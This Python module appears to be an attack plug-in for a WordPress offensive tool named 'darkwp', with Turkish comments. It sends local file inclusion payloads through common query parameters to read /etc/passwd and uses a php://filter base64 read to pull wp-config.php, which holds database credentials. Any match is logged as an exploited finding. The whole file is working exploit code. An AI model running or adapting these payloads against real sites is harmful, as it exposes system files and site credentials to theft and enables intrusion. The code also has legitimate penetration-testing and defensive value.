# agents/tier37.py — v24: WPLfiAgent — parametre LFI / CVE-2026-87902 tarzi pagename traversal denemesi
import sys, os, re
from urllib.parse import urlsplit, quote

dw = sys.modules.get("darkwp") or sys.modules.get("__main__")
Agent = dw.Agent

PARAMS = ("pagename", "page", "file", "path", "template", "view", "include", "inc", "load", "doc")
PAYLOADS = [
    "../../../../etc/passwd",
    "....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "/etc/passwd",
    "php://filter/convert.base64-encode/resource=../../../../wp-config",
]


def _root(bus):
    try:
        sp = urlsplit(getattr(bus, "target", "") or "")
        return (sp.scheme or "https") + "://" + (getattr(bus, "host", None) or sp.netloc) + "/"
    except Exception:
        return ""


def _int_env(k, d):
    try:
        v = os.environ.get(k)
        return int(v) if v not in (None, "") else d
    except Exception:
        return d


class WPLfiAgent(Agent):
    name = "WPLfiAgent"

    def followup(self, bus, http):
        if bus.data.get("_wplfi_done"):
            return
        bus.data["_wplfi_done"] = True
        tech = " ".join(str(x) for x in (bus.data.get("tech") or []))
        if ("WordPress" not in tech) and not bus.data.get("wp"):
            return
        root = _root(bus)
        if not root:
            return
        maxn = _int_env("DARKWP_LFI_MAX", 80)
        n = 0
        hit = None
        for param in PARAMS:
            for pl in PAYLOADS:
                if n >= maxn or hit:
                    break
                n += 1
                url = root + "?" + param + "=" + quote(pl, safe="")
                try:
                    r = http.request(url)
                except Exception:
                    r = None
                if not r:
                    continue
                t = r.text or ""
                if ("root:x:" in t) or ("root:*:" in t):
                    hit = (param, pl, url, t)
                    break
                if ("base64-encode" in pl) and ("PD9waHA" in t):  # <?php base64
                    hit = (param, pl, url, t)
                    break
            if hit:
                break
        try:
            bus.log(" [lfi] %d deneme %s" % (n, ("BULUNDU: " + hit[0] + "=" + hit[1][:40]) if hit else "- yok"))
        except Exception:
            pass
        if not hit:
            return
        param, pl, url, t = hit
        try:
            ev = t[:600].replace("\n", " ")[:400]
            bus.add_finding("LFI: %s parametresi (%s)" % (param, pl[:40]), "High", url,
                            detail="param=%s payload=%s" % (param, pl),
                            evidence=ev, exploited=True,
                            how="GET %s" % url[:180], category="LFI", confidence="kesin")
            bus.data.setdefault("lfi_hits", []).append({"param": param, "url": url})
        except Exception:
            pass
